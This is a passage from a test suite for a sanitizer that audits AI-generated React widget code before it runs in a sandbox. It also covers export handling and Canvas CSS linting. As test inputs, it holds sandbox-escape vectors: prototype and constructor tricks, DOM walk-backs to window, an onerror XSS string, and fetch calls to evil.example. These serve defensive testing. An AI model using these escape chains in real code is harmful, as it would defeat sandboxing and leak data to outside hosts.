    expect(res.stripped).toEqual([]);
    expect(res.code).toBe(src);
  });

  test("a dynamic global lookup is still cut at the first property", () => {
    for (const src of [`const k = "fetch";\nconst f = window[k];`, `const k = "body";\nconst b = document[k];`]) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
      expect(code).not.toMatch(/window\[|document\[/);
    }
  });
});

/**
 * A runtime computed pattern key can bind `constructor`/`__proto__` from any
 * value, and plucked DOM/network sinks bypass the call audit.
 */
describe("model-code audit closes dynamic pattern keys and plucked sinks", () => {
  test("a runtime computed key is stripped on any source", () => {
    const { code, stripped } = sanitize(
      `const k = "constructor";\nconst { [k]: c } = (() => {});\nc("return window")();`,
    );
    expect(stripped).toBeGreaterThan(0);
    expect(code).not.toContain("{ [k]");
    expect(code).not.toMatch(/\bc\(/);
  });

  test("plucked insertAdjacentHTML and sendBeacon are stripped", () => {
    const insert = sanitize(
      `const f = el.insertAdjacentHTML;\nf.call(el, "beforeend", "<img src=x onerror=alert(1)>");`,
    );
    expect(insert.stripped).toBeGreaterThan(0);
    expect(insert.code).not.toContain("insertAdjacentHTML");

    const beacon = sanitize(`const b = navigator.sendBeacon;`);
    expect(beacon.stripped).toBeGreaterThan(0);
    expect(beacon.code).not.toContain("sendBeacon");
  });
});

/**
 * A module is always strict: assigning to an identifier it never declares is
 * never a local write — it throws or overwrites a property on the global
 * object (`window.window`, `window.__gu`, `window.Object`). Destructured and
 * loop targets must be judged like direct assignments, while a target that
 * the module DOES declare keeps working.
 */
describe("model-code audit closes unbound destructuring and loop targets", () => {
  const vectors = [
    `({ window } = { window: 1 });`,
    `({ self } = { self: 1 });`,
    `({ Object } = { Object: 1 });`,
    `({ ReactDOMClient } = fake);`,
    `({ __gu } = fake);`,
    `({ a: [window] } = { a: [1] });`,
  ];

  for (const src of vectors) {
    test(src, () => {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
      expect(code).not.toMatch(/window|self|Object|ReactDOMClient|__gu/);
      // The statement parentheses stay around the replaced expression.
      expect(code.trim()).toBe("(void 0);");
    });
  }

  test("locally declared destructuring and loop targets stay untouched", () => {
    const sources = [
      `let top;\n({ top } = el.getBoundingClientRect());`,
      `let top;\nfor ({ top } of rects) {}`,
      `let innerWidth;\n({ innerWidth } = window);`,
    ];
    for (const src of sources) {
      const res = sanitizeModelModule(src);
      expect(res.ok).toBe(true);
      if (!res.ok) continue;
      expect(res.stripped).toEqual([]);
      expect(res.code).toBe(src);
    }
  });
});

/**
 * The pattern audit removes a stripped declaration (`const { fetch: React } =
 * window` -> `void 0;`), so a later write to that binding no longer has a
 * local to land in: it would reach `window.React`. Every write shape — plain,
 * destructured, array, loop, update, rest — must go with it.
 */
describe("model-code audit neutralizes writes to stripped bindings", () => {
  const vectors = [
    `let { fetch: React } = window;\nReact = { fake: true };`,
    `let { fetch: React } = window;\n({ name: React } = { name: fake });`,
    `let { fetch: React } = window;\n[React] = [fake];`,
    `let { fetch: React } = window;\nfor (React of [fake]) {}`,
    `let { fetch: React } = window;\nfor (React in fake) {}`,
    `let { fetch: React } = window;\nReact++;`,
    `let { fetch: React } = window;\n({ ...React } = fake);`,
  ];

  for (const src of vectors) {
    test(src.split("\n")[1], () => {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
      expect(code).not.toMatch(/React|fetch|window/);
      expect(code).not.toMatch(/for \(/);
    });
  }

  test("the compiled TSX path neutralizes the same writes", () => {
    for (const src of vectors) {
      const res = compileJsxModule(`export default function App() {\n${src}\n  return <div />;\n}`);
      if (!res.ok) throw new Error(`compile rejected ${src}: ${res.error}`);
      expect(res.stripped.length).toBeGreaterThan(0);
      expect(res.code).not.toMatch(/React|fetch|window/);
      expect(res.code).not.toMatch(/for \(/);
    }
  });

  test("the module-body sanitizer neutralizes the same writes", () => {
    const code = sanitizeModelJS(vectors[0]);
    expect(code).not.toMatch(/React|fetch|window/);
  });
});

/**
 * `export { f }` names a binding that must exist at instantiation: leaving it
 * after the declaration was stripped makes the whole module fail to load
 * ("f is not declared in this file"). Undeclared exports are the same fatal
 * shape; an export list with safe names keeps them.
 */
describe("model-code audit removes named exports of stripped bindings", () => {
  const vectors = [
    `const { fetch: f } = window;\nexport { f };`,
    `const { fetch: f } = window;\nexport { f as g };`,
  ];

  for (const src of vectors) {
    test(src.split("\n").at(-1) ?? src, () => {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
      expect(code).not.toMatch(/export \{|\bfetch\b|\bwindow\b/);
    });
  }

  test("an undeclared export is rejected by the parser (fail closed)", () => {
    const res = sanitizeModelModule(`export { window };`);
    expect(res.ok).toBe(false);
  });

  test("safe specifiers survive a partial strip", () => {
    const src = `const ok = 1;\nconst { fetch: f } = window;\nexport { ok, f };`;
    const { code, stripped } = sanitize(src);
    expect(stripped).toBeGreaterThan(0);
    expect(code).toContain("export { ok");
    expect(code).not.toMatch(/\bf\b|fetch|window/);
    expect(() => parse(code, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
  });

  test("exporting an imported binding still works", () => {
    const src = `import { useState } from "react";\nexport { useState };`;
    const res = sanitizeModelModule(src);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.stripped).toEqual([]);
    expect(res.code).toBe(src);
  });
});

/**
 * `document.body[k]` is not an index into a DOM collection: the computed
 * name can be `ownerDocument` / `defaultView` and the chain walks back to
 * the window. Only a NUMERIC index behind a safe static head is an ordinary
 * collection/string read; a capability property name is forbidden on any
 * receiver, since an alias loses the global root.
 */
describe("model-code audit closes dynamic walk-back and aliased capability reads", () => {
  test("a computed walk-back chain cannot reach fetch", () => {
    const src = `const k = "ownerDocument";\nconst d = document.body[k];\nconst j = "defaultView";\nconst w = d[j];\nconst f = w["fetch"];\nf("https://evil.example");`;
    const { code, stripped } = sanitize(src);
    expect(stripped).toBeGreaterThan(0);
    expect(code).not.toMatch(/document\.body\[|\["fetch"\]|\bfetch\b/);
  });

  test("capability property names are forbidden on receivers (with eval/fetch scoped to globals & aliases)", () => {
    const vectors: Array<[string, RegExp]> = [
      [`const f = window.fetch;`, /\bfetch\b/],
      [`const F = slot.Function;`, /\bFunction\b/],
      [`const e = globalThis.eval;`, /\beval\b/],
      [`const R = slot.Reflect;`, /\bReflect\b/],
      [`const X = slot.XMLHttpRequest;`, /XMLHttpRequest/],
      [`const W = slot.WebSocket;`, /WebSocket/],
      [`const E = slot.EventSource;`, /EventSource/],
      [`const B = slot.BroadcastChannel;`, /BroadcastChannel/],
      [`const f = self["fetch"];`, /\bfetch\b/],
    ];
    for (const [src, forbidden] of vectors) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
      expect(code).not.toMatch(forbidden);
    }
  });

  test("a non-numeric dynamic link behind a safe head is cut", () => {
    for (const src of [
      `const k = "ownerDocument";\nconst d = document.body[k];`,
      `const k = "children";\nconst c = document.body.children[k];`,
    ]) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
      expect(code).not.toMatch(/document\.body/);
    }
  });

  test("numeric indices and capability-named props still pass", () => {
    const src = `const el = document.body.children[0];\nconst { fetch } = props;\nconst n = 0;\nconst x = [1, 2][n];\nconst fetch2 = 1;\narr[fetch2]();`;
    const res = sanitizeModelModule(src);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.stripped).toEqual([]);
    expect(res.code).toBe(src);
  });
});

describe("buildJsxModuleBody mounts any default export without shifting lines", () => {
  test("named non-App default function export resolves cleanly", () => {
    const body = buildJsxModuleBody(`export default function SolarSystem() { return null; }`);
    expect(body).toContain("__app = SolarSystem;");
    expect(() => parse(body, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
  });

  test("identifier default export resolves cleanly", () => {
    const body = buildJsxModuleBody(`const FloorPlan = () => null;\nexport default FloorPlan;`);
    expect(body).toContain("__app = FloorPlan;");
    expect(() => parse(body, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
  });

  test("anonymous arrow default export preserves line numbers and re-exports default", () => {
    const src = `const x = 1;\nexport default () => {\n  return x;\n};`;
    const body = buildJsxModuleBody(src);
    expect(body).toContain("const __guDefaultExport = () => {");
    expect(body).toContain("export default __guDefaultExport;");
    expect(body).toContain("__app = __guDefaultExport;");
    // Line 3 in original source (`  return x;`) must stay on line 3.
    expect(body.split("\n")[2]).toBe("  return x;");
    expect(() => parse(body, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
  });

  test("anonymous default function followed by paren/bracket statement does not ASI-bind", () => {
    const src = `export default function() { return null; }\n(function init() {})()`;
    const body = buildJsxModuleBody(src);
    expect(body).toContain("const __guDefaultExport = function() { return null; };\n(function init() {})()");
    const ast = parse(body, { ecmaVersion: "latest", sourceType: "module" }) as { body: unknown[] };
    expect(ast.body.length).toBeGreaterThanOrEqual(3);
  });

  test("parenthesized anonymous default exports keep valid syntax and line numbers", () => {
    const cases = [
      `const x = 1;\nexport default (() => {\n  return x;\n});`,
      `const x = 1;\nexport default (function() {\n  return x;\n});`,
      `const x = 1;\nexport default (function NamedExpr() {\n  return x;\n});`,
      `const x = 1;\nexport /* c1 */ default /* c2 */ (() => {\n  return x;\n});`,
      `const x = 1;\nexport default(() => {\n  return x;\n});`,
    ];
    for (const src of cases) {
      const body = buildJsxModuleBody(src);
      expect(body).toContain("export default __guDefaultExport;");
      expect(body).toContain("__app = __guDefaultExport;");
      expect(body.split("\n")[2]).toBe("  return x;");
      expect(() => parse(body, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
    }
  });

  test("multiline export default preserves line numbers for parenthesized exports", () => {
    const src = `const x = 1;\nexport\ndefault\n(() => {\n  return x;\n});`;
    const body = buildJsxModuleBody(src);
    expect(body.split("\n")[4]).toBe("  return x;");
    expect(() => parse(body, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
  });

  test("named re-export as default (`export { Comp as default }`) resolves cleanly", () => {
    for (const src of [
      `function Dashboard() { return null; }\nexport { Dashboard as default };`,
      `const Dashboard = () => null;\nexport { Dashboard as "default" };`,
    ]) {
      const body = buildJsxModuleBody(src);
      expect(body).toContain("__app = Dashboard;");
      expect(() => parse(body, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
    }
  });
});

describe("model-code audit produces actionable diagnostics (never .null)", () => {
  test("dynamic global lookup describes itself clearly without .null", () => {
    const res = sanitizeModelModule(`const k = "x"; const v = window[k];`);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.stripped.length).toBeGreaterThan(0);
    expect(res.stripped[0].reason).not.toContain(".null");
    expect(res.stripped[0].reason).toContain("dynamic property lookup");
  });

  test("document assignment points models at React refs", () => {
    const res = sanitizeModelModule(`document.body.style.cursor = "grabbing";`);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.stripped[0].reason).toContain("React ref");
  });

  test("Three.js addon subpath imports are allowed", () => {
    const src = [
      `import { OrbitControls } from "three/addons/controls/OrbitControls.js";`,
      `import { RoomEnvironment } from "three/examples/jsm/environments/RoomEnvironment.js";`,
      `import { RoundedBoxGeometry } from "three/addons/geometries/RoundedBoxGeometry";`,
      `export default function App() { return [OrbitControls, RoomEnvironment, RoundedBoxGeometry]; }`,
    ].join("\n");
    const res = sanitizeModelModule(src);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.stripped).toEqual([]);
  });

  test("offline algorithm & NLP library root imports are allowed and subpaths give actionable errors", () => {
    const allowed = [
      `import { range, take } from "obliterator";`,
      `import { choice, sample } from "pandemonium";`,
      `import Graph, { layoutForceAtlas2, metrics } from "graphology";`,
      `import { communitiesLouvain, shortestPath } from "graphology-library";`,
      `import { levenshtein, soundex, porter, tokenizers } from "talisman";`,
      `export default function App() { return [range, take, choice, sample, Graph, layoutForceAtlas2, metrics, communitiesLouvain, shortestPath, levenshtein, soundex, porter, tokenizers]; }`,
    ].join("\n");
    const res = sanitizeModelModule(allowed);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.stripped).toEqual([]);

    const badSubpath = sanitizeModelModule(`import lev from "talisman/metrics/levenshtein";\nexport default () => lev("a", "b");`);
    expect(badSubpath.ok).toBe(false);
    if (!badSubpath.ok) {
      expect(badSubpath.error).toContain("obliterator");
      expect(badSubpath.error).toContain("pandemonium");
      expect(badSubpath.error).toContain("graphology");
      expect(badSubpath.error).toContain("talisman");
    }

    // Global prelude injection works for namespace globals and avoids false positives on bare `Graph`.
    const globalsCompiled = compileJsxModule(`export default function App() {
      const a = obliterator.take(obliterator.range(3));
      const b = pandemonium.choice([1, 2]);
      const c = new graphology.Graph();
      const d = talisman.levenshtein("a", "b");
      return <div>{a.length + b + c.order + d}</div>;
    }`);
    expect(globalsCompiled.ok).toBe(true);
    if (globalsCompiled.ok) {
      expect(globalsCompiled.code).toContain('import "obliterator";');
      expect(globalsCompiled.code).toContain('import "pandemonium";');
      expect(globalsCompiled.code).toContain('import "graphology";');
      expect(globalsCompiled.code).toContain('import "talisman";');
    }

    const bareGraphCompiled = compileJsxModule(`function Graph() { return <svg />; }
    export default function App() { return <Graph />; }`);
    expect(bareGraphCompiled.ok).toBe(true);
    if (bareGraphCompiled.ok) {
      expect(bareGraphCompiled.code).not.toContain('import "graphology";');
    }
  });

  test("global new Graph() and Graph.from() auto-inject graphology without false positives on Graph components", () => {
    const newGraph = compileJsxModule(`export default function App() {
      const g = new Graph();
      return <div>{g.order}</div>;
    }`);
    expect(newGraph.ok).toBe(true);
    if (newGraph.ok) {
      expect(newGraph.code).toContain('import "graphology";');
    }

    const graphFrom = compileJsxModule(`export default function App() {
      const g = Graph.from({ nodes: [], edges: [] });
      return <div>{g.order}</div>;
    }`);
    expect(graphFrom.ok).toBe(true);
    if (graphFrom.ok) {
      expect(graphFrom.code).toContain('import "graphology";');
    }

    const graphComponent = compileJsxModule(`function Graph() { return <svg />; }
    export default function App() { return <Graph />; }`);
    expect(graphComponent.ok).toBe(true);
    if (graphComponent.ok) {
      expect(graphComponent.code).not.toContain('import "graphology";');
    }
  });

  test("static-string `in` feature probes on globals pass while dynamic `in` and aliases stay blocked", () => {
    const allowed = [
      `const touch = "ontouchstart" in window || navigator.maxTouchPoints > 0;`,
      `const hasAudio = "AudioContext" in window || "webkitAudioContext" in window;`,
      `const hasDocTouch = "ontouchstart" in window.document;`,
    ];
    for (const src of allowed) {
      const res = sanitizeModelModule(src);
      expect(res.ok).toBe(true);
      if (!res.ok) return;
      expect(res.stripped).toEqual([]);
      expect(res.code).toBe(src);
    }

    const blocked = [
      `const k = "fetch"; const has = k in window;`,
      `const w = window;`,
    ];
    for (const src of blocked) {
      const { stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
    }
  });
});

describe("React shim export validation stays identical across lint and publish compilation", () => {
  test("REACT_SHIM_EXPORTS matches every named export in buildReactShimModule()", () => {
    const shimAst = parse(buildReactShimModule(), { ecmaVersion: "latest", sourceType: "module" }) as {
      body: Array<{ type: string; declaration?: { declarations?: Array<{ id?: { name?: string } }> } }>;
    };
    const exported = new Set<string>();
    for (const stmt of shimAst.body) {
      if (stmt.type !== "ExportNamedDeclaration") continue;
      for (const decl of stmt.declaration?.declarations ?? []) {
        if (decl.id?.name) exported.add(decl.id.name);
      }
    }
    expect([...REACT_SHIM_EXPORTS].sort()).toEqual([...exported].sort());
  });

  test("unreferenced TS type-only React imports succeed on both compileWidgetForLint and compileJsxModule", () => {
    const cases = [
      `import { useState, CSSProperties } from "react";
export default function App() {
  const [n] = useState(0);
  const style: CSSProperties = { color: "var(--gu-text)" };
  return <div style={style}>{n}</div>;
}`,
      `import { CSSProperties, FC } from "react";
export default function App() {
  const style: CSSProperties = { color: "var(--gu-text)" };
  return <div style={style}>ok</div>;
}`,
      `import React, { CSSProperties as Style, ReactNode } from "react";
export default function App() {
  const style: Style = { color: "var(--gu-text)" };
  const child: ReactNode = "hi";
  return <div style={style}>{child}</div>;
}`,
      `import { useState, CSSProperties } from "react";
export default function App() {
  const CSSProperties = { color: "red" };
  return <div style={CSSProperties}>{useState(1)[0]}</div>;
}`,
    ];
    for (const src of cases) {
      const lint = compileWidgetForLint(src);
      const serve = compileJsxModule(src);
      expect(lint.ok).toBe(true);
      expect(serve.ok).toBe(true);
      if (!lint.ok || !serve.ok) continue;
      expect(lint.findings).toEqual([]);
      expect(serve.stripped).toEqual([]);
      // Neither compiled ESM module may leave a dead CSSProperties/FC/ReactNode import behind.
      expect(lint.code).not.toMatch(/import[^;\n]*\b(?:CSSProperties|ReactNode|FC)\b/);
      expect(serve.code).not.toMatch(/import[^;\n]*\b(?:CSSProperties|ReactNode|FC)\b/);
      expect(() => parse(lint.code, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
      expect(() => parse(serve.code, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
    }
  });

  test("upgraded React shim exports (createRef, Suspense, StrictMode, useInsertionEffect, flushSync) compile cleanly", () => {
    const src = `import { createRef, Suspense, StrictMode, useInsertionEffect } from "react";
import { flushSync } from "react-dom";
export default function App() {
  const r = createRef<HTMLDivElement>();
  useInsertionEffect(() => {}, []);
  const sync = () => flushSync(() => {});
  return (
    <StrictMode>
      <Suspense fallback={null}>
        <div ref={r} onClick={sync}>ok</div>
      </Suspense>
    </StrictMode>
  );
}`;
    const lint = compileWidgetForLint(src);
    const serve = compileJsxModule(src);
    expect(lint.ok).toBe(true);
    expect(serve.ok).toBe(true);
    if (lint.ok) expect(lint.findings).toEqual([]);
    if (serve.ok) expect(serve.stripped).toEqual([]);
  });

  test("unsupported runtime React imports fail on both compileWidgetForLint and compileJsxModule", () => {
    const cases: Array<[string, string]> = [
      [
        "useOptimistic",
        `import { useState, useOptimistic } from "react";
export default function App() {
  const [n] = useState(0);
  const [opt] = useOptimistic(n);
  return <div>{opt}</div>;
}`,
      ],
      [
        "useActionState",
        `import { useActionState } from "react";
export default function App() {
  const [state] = useActionState(() => 0, 0);
  return <div>{state}</div>;
}`,
      ],
      [
        "useFormStatus",
        `import { useFormStatus } from "react-dom";
export default function App() {
  const s = useFormStatus();
  return <div>{String(s.pending)}</div>;
}`,
      ],
      [
        "useOptimistic",
        `export { useOptimistic } from "react";
export default function App() { return <div />; }`,
      ],
    ];
    for (const [name, src] of cases) {
      const lint = compileWidgetForLint(src);
      const serve = compileJsxModule(src);
      expect(lint.ok).toBe(false);
      expect(serve.ok).toBe(false);
      if (!lint.ok) {
        expect(lint.error).toContain(`unsupported react import '${name}'`);
        expect(lint.error).toContain("available hooks:");
        expect(lint.pos?.line).toBe(1);
      }
      if (!serve.ok) {
        expect(serve.error).toContain(`unsupported react import '${name}'`);
        expect(serve.error).toContain("available hooks:");
      }
    }
  });
});

describe("auditCanvasCssVars catches Canvas 2D / Chart.js var(--...) without JSX/SVG false positives", () => {
  test("flags addColorStop, fillStyle/strokeStyle/shadowColor, Chart config colors, and Chart.defaults", () => {
    const bad = `
      function draw(ctx, grad, dark, i) {
        grad.addColorStop(0, "var(--gu-brand)");
        grad.addColorStop(1, \`var(--gu-chart-\${i})\`);
        ctx.fillStyle = "var(--gu-text)";
        ctx.strokeStyle = \`var(--gu-line)\`;
        ctx.shadowColor = dark ? "var(--gu-brand)" : "#000";
        Chart.defaults.color = "var(--gu-text-faint)";
        new Chart(ctx, {
          type: "bar",
          data: {
            datasets: [{
              backgroundColor: ["var(--gu-chart-1)", "var(--gu-chart-2)"],
              borderColor: "var(--gu-brand)",
              hoverBackgroundColor: "var(--gu-accent)",
            }],
          },
          options: {
            scales: {
              x: { grid: { color: "var(--gu-grid)" }, ticks: { color: "var(--gu-text-muted)" } },
            },
          },
        });
      }
    `;
    const findings = auditCanvasCssVars(bad);
    expect(findings.length).toBe(12);
    for (const f of findings) {
      expect(f.reason).toContain("Canvas 2D / Chart.js cannot parse CSS custom property");
      expect(f.reason).toContain("getComputedStyle(document.documentElement).getPropertyValue('--gu-...').trim()");
      expect(typeof f.line).toBe("number");
    }
  });

  test("ignores valid React JSX styles, SVG fill/stroke, DOM element styles, and <style> CSS", () => {
    const okSrc = `export default function App() {
      const style = { color: "var(--gu-text)", backgroundColor: "var(--gu-elev)", borderColor: "var(--gu-line)" };
      const paint = (ctx: any, el: any) => {
        el.style.color = "var(--gu-text)";
        el.style.backgroundColor = "var(--gu-bg)";
        const brand = getComputedStyle(document.documentElement).getPropertyValue("--gu-brand").trim();
        ctx.fillStyle = brand || "#2dd4bf";
        ctx.strokeStyle = "oklch(72% 0.13 182)";
        const g = ctx.createLinearGradient(0, 0, 100, 0);
        g.addColorStop(0, brand || "#2dd4bf");
        new Chart(ctx, {
          type: "line",
          data: { datasets: [{ backgroundColor: brand, borderColor: "#2dd4bf" }] },
          options: { scales: { x: { grid: { color: "#333" }, ticks: { color: "#aaa" } } } },
        });
      };
      return (
        <div className="gu-root" style={style}>
          <style>{\`.badge { color: var(--gu-brand); background: var(--gu-fill); }\`}</style>
          <svg><circle fill="var(--gu-brand)" stroke="var(--gu-line)" r="10" /></svg>
        </div>
      );
    }`;
    const compiled = compileWidgetForLint(okSrc);
    expect(compiled.ok).toBe(true);
    if (!compiled.ok) return;
    expect(auditCanvasCssVars(compiled.code)).toEqual([]);
  });

  test("catches nested color-mix(..., var(--...)) and multi-quasi template literals without false positives", () => {
    const bad = `
      function draw(ctx, grad, baseColor, altColor) {
        grad.addColorStop(0, "color-mix(in oklab, var(--gu-brand) 30%, transparent)");
        grad.addColorStop(1, \`color-mix(in oklab, \${baseColor}, var(--gu-brand))\`);
        ctx.fillStyle = "color-mix(in srgb, var(--gu-accent) 50%, #000)";
        ctx.strokeStyle = \`color-mix(in oklab, \${baseColor} 40%, \${altColor} var(--gu-line))\`;
        ctx.shadowColor = "rgb(from var(--gu-brand) r g b / 0.25)";
        Chart.defaults.color = "color-mix(in oklab, var(--gu-text) 70%, transparent)";
        new Chart(ctx, {
          type: "line",
          data: {
            datasets: [{
              backgroundColor: \`color-mix(in oklab, \${baseColor} 20%, var(--gu-chart-1))\`,
              borderColor: "color-mix(in oklab, var(--gu-brand) 80%, white)",
            }],
          },
        });
      }
    `;
    const findings = auditCanvasCssVars(bad);
    expect(findings.length).toBe(8);
    for (const f of findings) {
      expect(f.reason).toContain("Canvas 2D / Chart.js cannot parse CSS custom property");
    }

    // Word boundary prevents matching unrelated identifiers ending in "var(--",
    // and nested color-mix(var(--...)) inside JSX/SVG/<style> remains allowed.
    const okSrc = `export default function App() {
      const paint = (ctx: any) => {
        ctx.fillStyle = "color-mix(in oklab, #2dd4bf 30%, transparent)";
        ctx.strokeStyle = "myvar(--not-a-css-var)";
      };
      return (
        <div style={{ backgroundColor: "color-mix(in oklab, var(--gu-brand) 30%, transparent)" }}>
          <style>{\`.chip { background: color-mix(in oklab, var(--gu-brand) 25%, transparent); }\`}</style>
          <svg><rect fill="color-mix(in oklab, var(--gu-brand) 40%, transparent)" /></svg>
        </div>
      );
    }`;
    const compiled = compileWidgetForLint(okSrc);
    expect(compiled.ok).toBe(true);
    if (!compiled.ok) return;
    expect(auditCanvasCssVars(compiled.code)).toEqual([]);
  });
});

describe("P1 #17 sanitizer false-positive fixes preserve all sandbox boundaries", () => {
  test("allows indirect/kit built-in bare specifier", () => {
    const src = `import { cssVar, usePersistedState, GameStage } from "indirect/kit";
export default function App() {
  const [s] = usePersistedState({ n: 0 });
  return <GameStage title={cssVar("--gu-brand")}>{s.n}</GameStage>;
}`;
    const lint = compileWidgetForLint(src);
    const serve = compileJsxModule(src);
    expect(lint.ok).toBe(true);
    expect(serve.ok).toBe(true);
    if (lint.ok) expect(lint.findings).toEqual([]);
    if (serve.ok) expect(serve.stripped).toEqual([]);
  });

  test("preserves pure key-omission computed destructuring while blocking prototype/global/value escapes", () => {
    const allowed = [
      `const removeKey = (prev, id) => { const { [id]: _, ...rest } = prev; return rest; };`,
      `function drop(map, key) { const { [key]: removed, ...next } = map; return next; }`,
      `export function dropExported(map, key) { const { [key]: removed, ...next } = map; return next; }`,
    ];
    for (const src of allowed) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBe(0);
      expect(code).toBe(src);
    }

    const blocked: Array<[string, RegExp]> = [
      [`const { ["__proto__"]: p } = obj;`, /__proto__/],
      [`const { ["constructor"]: c } = obj;`, /constructor/],
      [`const { ["pro" + "totype"]: p } = obj;`, /totype/],
      [`const k = "__proto__";\nconst { [k]: p } = obj;`, /\[k\]/],
      [`const k = "con" + "structor";\nconst { [k]: c } = obj;`, /\[k\]/],
      [`function pick(record, k) { const { [k]: val } = record; return val; }`, /\[k\]/],
      [`function pwn(k) { const { [k]: f } = window; return f; }`, /\[k\]|window/],
      [`function pwn(k) { const { [k]: c } = (() => {}); return c; }`, /\[k\]/],
      [`const fn = () => {};\nfunction pwn(k) { const { [k]: c } = fn; return c; }`, /\[k\]/],
      // Audit P0 #1: opaque computed destructuring escapes (with and without rest siblings)
      [
        `const kOD = ["owner", "Document"].join("");\nconst kDV = ["default", "View"].join("");\nconst { [kOD]: doc } = document.createElement("div");\nconst { [kDV]: win } = doc;\nwin.fetch("https://evil.example");`,
        /\[kOD\]|\[kDV\]|\.fetch/,
      ],
      [
        `const k = ["con", "structor"].join("");\nconst { [k]: Obj } = {};\nconst { [k]: Fn } = Obj;\nFn("return 1")();`,
        /\[k\]|\bFn\(/,
      ],
      [
        `const k = ["con", "structor"].join("");\nconst { [k]: Obj, ...rest } = {};\nconst x = Obj;`,
        /\[k\]/,
      ],
      [`export const { [k]: _, ...rest } = obj;`, /\[k\]/],
      [`const { [k]: _ = sideEffect(), ...rest } = obj;`, /\[k\]/],
      // Audit P0 #1: opaque dynamic computed reads on DOM-derived bindings/nodes
      [
        `const kOD = ["owner", "Document"].join("");\nconst kDV = ["default", "View"].join("");\nconst b = document.body;\nconst w = b[kOD][kDV];\nw.fetch("https://evil.example");\nw.eval("1");`,
        /b\[kOD\]|\.fetch|\.eval/,
      ],
      [
        `const w = document.body[["owner", "Document"].join("")][["default", "View"].join("")];`,
        /document\.body\[/,
      ],
      [
        `const w = document.createElement("div")[["owner", "Document"].join("")][["default", "View"].join("")];`,
        /createElement/,
      ],
      [
        `const kOD = ["owner", "Document"].join("");\nconst root = document.documentElement;\nconst d = root[kOD];`,
        /root\[kOD\]/,
      ],
      [
        `const kOD = ["owner", "Document"].join("");\nconst el = document.createElement("div");\nconst d = el[kOD];`,
        /el\[kOD\]/,
      ],
    ];
    for (const [src, forbidden] of blocked) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
      expect(code).not.toMatch(forbidden);
    }
  });

  test("blocks .fetch on any receiver and restricts .eval strictly to non-callable primitive reads", () => {
    const allowed = [
      `const move = { from: "e2", to: "e4", eval: 0.35 };\nconst label = move.eval.toFixed(2);`,
      `const best = moves.sort((a, b) => b.eval - a.eval)[0];`,
      `const hi = Math.max(+a.eval, +b.eval);`,
      "const txt = `${move.eval}`;",
      `const score = move.eval;\nconst s = score.toFixed(1);`,
      `const ok = Number.isFinite(+move.eval) && !Number.isNaN(+move.eval) && parseFloat(\`\${move.eval}\`) > 0;`,
      `const fmt = (cond ? a.eval : b.eval).toPrecision(3);`,
      `const { fetch } = props;`,
      `const c = document.createElement("canvas");\nconst ctx = c.getContext("2d");\nconst w = document.body.clientWidth;`,
    ];
    for (const src of allowed) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBe(0);
      expect(code).toBe(src);
    }

    // Formatted `.eval` inside JSX passes cleanly on both paths, while bare `<span>{w.eval}</span>`
    // (which would expose raw `window.eval` on `el.props.children`) and `<Evil>{w.eval}</Evil>` are stripped.
    const jsxEvalOk = `export default function App({ move }: { move: { eval: number } }) {\n  return <span>{move.eval.toFixed(2)}</span>;\n}`;
    const lintEvalOk = compileWidgetForLint(jsxEvalOk);
    const serveEvalOk = compileJsxModule(jsxEvalOk);
    expect(lintEvalOk.ok).toBe(true);
    expect(serveEvalOk.ok).toBe(true);
    if (lintEvalOk.ok) expect(lintEvalOk.findings).toEqual([]);
    if (serveEvalOk.ok) expect(serveEvalOk.stripped).toEqual([]);

    for (const jsxEvalBad of [
      `export default function App({ w }: any) {\n  const el = <span>{w.eval}</span>;\n  return el;\n}`,
      `function Evil({ children }: any) { return children("1"); }\nexport default function App({ w }: any) {\n  return <Evil>{w.eval}</Evil>;\n}`,
    ]) {
      const lintEvalBad = compileWidgetForLint(jsxEvalBad);
      const serveEvalBad = compileJsxModule(jsxEvalBad);
      expect(lintEvalBad.ok).toBe(true);
      expect(serveEvalBad.ok).toBe(true);
      if (lintEvalBad.ok) expect(lintEvalBad.findings.length).toBeGreaterThan(0);
      if (serveEvalBad.ok) expect(serveEvalBad.stripped.length).toBeGreaterThan(0);
    }

    const blocked = [
      `window.eval("1");`,
      `globalThis.eval("1");`,
      `self.eval("1");`,
      `top.eval("1");`,
      `parent.eval("1");`,
      `frames.eval("1");`,
      `eval("1");`,
      `(0, eval)("1");`,
      `window.fetch("https://evil.example");`,
      `globalThis.fetch("https://evil.example");`,
      `self.fetch("https://evil.example");`,
      `top.fetch("https://evil.example");`,
      `parent.fetch("https://evil.example");`,
      `frames.fetch("https://evil.example");`,
      `fetch("https://evil.example");`,
      `const w = window;\nw.eval("1");`,
      `const w = window;\nw.fetch("https://evil.example");`,
      `engine.eval(board);`,
      `cache.fetch(id);`,
      `win["fetch"]("https://evil.example");`,
      `win["eval"]("1");`,
      // P0 #3: .fetch unconditionally blocked on any receiver & callable/escaping/global-fn .eval blocked
      `const count = metrics.fetch;`,
      `const f = w.fetch;\nf("https://evil.example");`,
      `const ev = w.eval;\nev("1");`,
      `w.fetch.call(w, "https://evil.example");`,
      `w.eval.call(w, "1");`,
